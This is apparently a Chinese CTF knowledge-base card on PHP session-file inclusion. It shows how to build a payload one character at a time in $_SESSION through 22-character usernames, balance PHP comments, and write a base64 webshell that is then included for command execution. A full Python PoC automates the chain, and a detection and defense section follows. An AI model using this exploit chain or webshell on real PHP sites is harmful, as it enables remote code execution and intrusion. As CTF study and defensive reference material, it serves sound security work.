---
id: web-php-file-inclusion-session-variable-concat-username-append-php-tag
title: 单点 Session 文件包含的 $_SESSION 变量拼接写码：用 ≤22 字符用户名（`<?=$_SESSION[a].='X'/*` 形式）逐轮给 $_SESSION[a] 追加一个字符，尾随 /* 开注释、靠值首 */ 闭合，拼出含 <?= 与反引号命令的串后包含 sess 文件即执行
type: scenario
domain: web
path: web/php/file-inclusion
technique: session-file-inclusion-session-variable-concat-username-append-php-tag
tags:
- php
- file-inclusion
- session
- lfi
- username-injection
- session-serialization
- php-comment
- payload-construction
- webshell
- rce
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1450
  verified_at: '2026-12-21T02:47:08+08:00'
  notes: 已对照原文与图片核对：用户名 <=22 字符、$_SESSION[a] 拼接 payload1（设 */、追加 ; " < ? = 空格）、payload2 逐字符拼反引号 echo base64|base64 -d >> upload/<md5>/command.txt、payload3 追加 '' ? > 后以 <?=$_SESSION[a]?> 触发，均与原文脚本一致；PD89YCRfR0VUWzFdYDsK 经 echo 解码为 <?=`$_GET[1]`;；图 09 命令执行回显一致；卡片无原题地址/邮箱/flag；未复跑。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-session-variable-concat-username-append-php-tag/
draft: false
kb_aliases:
- $_SESSION 变量拼接
- session 变量拼接写码
- _SESSION[a] 逐字符 append
- 用户名 22 字符 拼 payload
- Session 文件自包含累积
- 单点 LFI 拼 session
- session concat payload
---

## 一句话结论

只有一处 LFI（`include($_GET['page'])`）+ 一个 ≤22 字符的用户名可写进 `$_SESSION['action']` 日志时，可以用「`$_SESSION` 变量拼接」把代码一点点攒进 session 文件：每轮把用户名设成 `<?=$_SESSION[a].='X'/*`（正好 22 字符）→ 让日志带上它 → 包含 `/var/lib/php/sessions/sess_<PHPSESSID>`，`<?=` 那句就把字符 X 追加进 `$_SESSION['a']`（请求结束 PHP 把修改后的 $_SESSION 写回文件，跨请求持久化）；尾随的 `/*` 开块注释，由同一文件里 `a|s:N:"...";` 行的值首 `*/` 闭合。先拼出前缀 `*/;"<?= `（`;` 结束语句、`"` 开字符串吸收尾部、`<?=` 留作 HTML 模式下的 PHP 开标签），再逐字符拼进反引号命令，最后补 `?>` 并用用户名 `<?=$_SESSION[a]?>` 触发：这次没有 `/*`，HTML 模式一路走到序列化行的 `<?=`，反引号命令被执行，把 base64 的一句话写进 `upload/<md5(salt+email)>/command.txt` 后直接包含即可。

## 原理

- **前提（同站的三个原语）**：`include($_GET['page'])` 的 LFI；`setting.php` 可把用户名改成 ≤22 字符；`admin.php` 送宠物时 `$_SESSION['action'] = '['.date(...).'] gave '.$_POST['pet'].' to player '.search_name_by_mail($conn,$_POST['email'])` 把用户名以明文拼进 `$_SESSION`，并在请求结束时序列化写入 `/var/lib/php/sessions/sess_<PHPSESSID>`。因为 session 文件里出现 `<?...` 就会被 PHP 当代码执行，用户名就是写进 session 的 PHP 载荷 —— 但一次只有 22 字符，且 GET/POST 还有黑名单（`//`、成对反引号、`(…)` 等）。
- **累积器**：把用户名设成 `<?=$_SESSION[a].='X'/*`（18 字符前缀 + 1 个字符 + 3 字符 = 22）。包含 session 文件时它被解析为 `echo $_SESSION[a].='X';`，给 `$_SESSION['a']` 追加字符 X；请求结束时 PHP 把被改动的 `$_SESSION`（含新前缀）写回会话文件 → 下一轮 session_start 读回，继续追加，**跨请求持久化**。
- **`/*` 与 `*/` 的配平**：`.='X'/*` 末尾的 `/*` 打开块注释，会把后面的序列化尾巴 `";` 以及 rest 全吞掉；但同一 session 文件里接下来就是 `a|s:N:"<value>";` 这一行，而 `<value>` 的第一个字符起就存着我们之前拼好的 `*/` —— 注释在此闭合。
  - 所以最早一步要用 `<?=$_SESSION[a]='*/'?>`（注意不是 `/*` 结尾）把值先设成 `*/`；随后拼 `;`、`"`、`<` 的几轮用 `?>` 结尾（不开注释），拼 `?`、`=`、空格 的几轮才用 `/*` 结尾。到这时值为 `*/;"<?<`… 按顺序：`*/`（将来闭注释）、`;`（结束 `echo $_SESSION[a].='X'` 语句）、`"`（开一个双引号字符串）、`<?=`（给最终触发时用的 PHP 开标签）。
  - 注释闭合后解析器回到 PHP 模式，看到的就是 `;"<?= ...`：`;` 结束语句，`"` 开字符串，直到序列化行自己的收尾 `"` 才结束，中间内容（包括反引号）都只是字符串字面量，不会提前执行、也不会语法错误。没有 `*/` 兜底则 `/*` 到 EOF 未闭合报错；没有 `;`/`"` 则 `<?=` 落在 PHP 模式里报错。
- **拼反引号命令**：对命令字符串 `` `echo PD89YCRfR0VUWzFdYDsK|base64 -d >> upload/<md5(salt+email)>/command.txt` `` 的每个字符 c，发一轮用户名 `<?=$_SESSION[a].='c'/*` 并触发包含。黑名单只在每轮单独看这个 22 字符用户名（单反引号、无 `//`、无括号），都过得去。
- **收尾并触发**：再追加 `?`、`>`（原文中间还有一轮追加空串 `''`），值成为 `*/;"<?= ` + 反引号命令 + `?>`。最后把用户名设成 `<?=$_SESSION[a]?>` 再送宠物 + 包含 session 文件：这一轮 action 行没有 `/*`，解析一路在 HTML 模式，走到 `a|s:N:"*/;"` 行里的 `<?=` → 进入 PHP 模式执行 `echo `…`` `（反引号 shell）→ `?>` 收尾；反引号里的 `echo <base64> | base64 -d >> upload/<md5>/command.txt` 把 `<?=`$_GET[1]`;` 写进 command.txt（`PD89YCRfR0VUWzFdYDsK` 的 base64 解码结果）。之后直接 `?page=upload/<md5>/command.txt&1=<命令>` 即可执行命令。
- **为什么算「单点」**：只用到 LFI 这一处缺陷（外加用户名可控、admin 送宠物日志），不需要 Cookie 跳板、php://filter，也不需要 command 写入接口；代价是请求数多（每个字符一轮）、依赖 JSON 式的序列化顺序与 `a` 变量能被 session 持久化。

## 触发条件

- 存在 `include($_GET['page'])` 一类 LFI，能包含 `session.save_path` 下的 `sess_<PHPSESSID>`（默认 `/var/lib/php/sessions/`）。
- 有一个用户可控、长度不大但 ≥ 22 字符空间（可放下 `<?=$_SESSION[a].='X'/*`）的字符串会被原样写进 `$_SESSION` 并在随后被 include 解析（此处是 admin 送宠物时 `search_name_by_mail` 返回的用户名）。
- PHP 用默认的 session 序列化（`key|s:N:"...";`）且 `$_SESSION` 的修改会写回文件（session_start 后的正常行为）。
- 黑名单只检查单次输入：不含 `//`、成对反引号、`(…)` 时可通过（单反引号、单引号、`<?=`、`/*` 等都能传）。
- 攻击者已能访问 admin 页送宠物（如先经 ECB CPA 伪造 `_role`），并知道自己的 `PHPSESSID` 与 `md5(salt+email)` 目录名。

## 利用步骤

1. 登录并提权到可送宠物的 admin（同题可先用 ECB CPA 拿 salt 伪造 `_role`）；确认 LFI 能读 `?page=/var/lib/php/sessions/sess_<PHPSESSID>`。
2. 写一个 `do(name)`：`POST ?page=setting.php` 改名为 name → `POST ?page=admin.php` 给自己邮箱送一只宠物（把 name 写进 `$_SESSION['action']`）→ `GET ?page=/var/lib/php/sessions/sess_<PHPSESSID>` 触发包含。
3. 建前缀：依次 `do('<?=$_SESSION[a]=\'*/\'?>')`，再 `do` 拼 `;`、`"`、`<`（`?>` 结尾），再拼 `?`、`=`、空格（`/*` 结尾）→ 值为 `*/;"<?= `。
4. 逐字符 `do("<?=$_SESSION[a].='%s'/*" % c)` 拼完整个命令 `` `echo PD89YCRfR0VUWzFdYDsK|base64 -d >> upload/<md5>/command.txt` ``。
5. 再 `do` 拼 `?`、`>`（原文另有一轮空串）→ 值 `*/;"<?= `cmd`?>`。
6. 最后一次 `do('<?=$_SESSION[a]?>')` 触发：session 文件里序列化行上的 `<?=` 被执行，反引号命令写 command.txt。
7. 访问 `?page=upload/<md5(salt+email)>/command.txt&1=<命令>` 得到命令执行结果。

## PoC

```python
import requests, hashlib

BASE = "http://target/"
SESSID = "<PHPSESSID>"
EMAIL = "<自己邮箱>"
SALT = "<ECB CPA 恢复出的 salt>"
cookie = {"PHPSESSID": SESSID, "_role": "<sha256(admin+salt)>"}

def do(name):
    requests.post(BASE + "?page=setting.php", cookies=cookie, data={"name": name, "submit": "Edit"})
    requests.post(BASE + "?page=admin.php", cookies=cookie,
                  data={"pet": "babydragon", "email": EMAIL, "submit": "Give"})
    # 包含自己的 session 文件，执行 action 里的 <?=... 代码
    requests.get(BASE, cookies=cookie, params={"page": "/var/lib/php/sessions/sess_" + SESSID})

# 1) 前缀：先设为 */，再拼 ; " < ? = 空格 → 值 = */;"<?= 
for p in ["<?=$_SESSION[a]='*/'?>", "<?=$_SESSION[a].=';'?>", '<?=$_SESSION[a].=\'"\'?>',
          "<?=$_SESSION[a].='<'?>", "<?=$_SESSION[a].='?'/*", "<?=$_SESSION[a].='='/*",
          "<?=$_SESSION[a].=' '/*"]:
    do(p)

# 2) 逐字符拼反引号命令写 base64 一句话
md5dir = hashlib.md5((SALT + EMAIL).encode()).hexdigest()
cmd = "`echo PD89YCRfR0VUWzFdYDsK|base64 -d >> upload/%s/command.txt`" % md5dir
for ch in cmd:
    do("<?=$_SESSION[a].='%s'/*" % ch)

# 3) 收尾 ?> 并触发（原文在 ?> 前还有一轮空串）
do("<?=$_SESSION[a].=''/*")
do("<?=$_SESSION[a].='?'/*")
do("<?=$_SESSION[a].='>'/*")
do("<?=$_SESSION[a]?>")            # 这一轮无 /* 注释，序列化行的 <?= 被执行

# 4) 直接包含写好的 command.txt：<?=`$_GET[1]`;（base64 PD89YCRfR0VUWzFdYDsK）
r = requests.get(BASE, cookies=cookie,
                 params={"page": "upload/%s/command.txt" % md5dir, "1": "uname -a"})
print(r.text)
```

```text
# 最终攒出的 $_SESSION[a] 值（序列化后 session 文件里的样子）：
#   a|s:<len>:"*/;"<?= `echo PD89YCRfR0VUWzFdYDsK|base64 -d >> upload/<md5>/command.txt`?>";
# 触发请求时该行以 HTML 模式被读到 <?= ，於是执行反引号命令；?page=upload/<md5>/command.txt&1=ls 即可用命令
```

## 变体与关联

- 关联：[[web-php-file-inclusion-session-poisoning-sess-file]] —— 基础 Session 文件包含（POST 参数写入 $_SESSION 后 include sess_ 文件）；本卡是同一底层下「不靠额外写文件/不靠 Cookie、只用用户名 22 字符逐次拼接」的构造法。
- 关联：[[web-php-file-inclusion-session-file-cookie-jump-phpfilter-base64-decode]]（同文另一卡）—— 有 command 写入接口和 Cookie 未过滤时，用 `<?=include"$_COOKIE[a]` + php://filter 两跳更省请求；本卡是缺这两点时的单点替代解。
- 关联：[[web-generic-xss-js-double-reflection-syntax-rebalance-comment-stitch]] —— 同为「跨多次反射拼接注释/语法配平」的 payload 构造思路，可对照。
- 关联：[[crypto-aes-ecb-byte-at-a-time-salt-recovery-session-lfi-role-cookie-forge]]（同文另一卡）—— salt 与 admin 权限的来源。
- 变体：可用其它 `$_SESSION` 变量名做累积器；没有 `?>$` 结尾限制时可把 `<?=...?>` 的 `?>` 用别的方式补；若用户名上限略小，可改用更短的点号拼接（如 `$_SESSION[a].=`）缩短每轮字符。
- 边界：用户名长度不够 22、session 序列化不是 `key|s:N:"…";` 或会被转义、不能重复写同一个可控字段、没有送宠物这类把用户名拼进 $_SESSION 的日志点时，本手法不成立。

## 检测与防御

- 检测：同一账号短时间成百上千次 `setting.php` 改名（名字形如 `<?=$_SESSION[a].='X'/*`）+ 每次紧跟 `admin.php` 送宠物与 `?page=/var/lib/php/sessions/sess_*`；session 文件里出现 `$_SESSION[`、`/*` 等代码片段。
- 防御：不要把用户可控字符串（用户名）拼进 `$_SESSION` 的任何字段；`page` 参数用白名单映射，禁止包含 session 目录；对用户名做字符白名单（禁止 `<`、`?`、引号、`$` 等）。
- 加固：`session.save_path` 放不可被 include 的路径；对改名接口限速；session 数据落盘前做过滤/编码（如对存入 session 的字段做 htmlspecialchars 或仅存 id）。
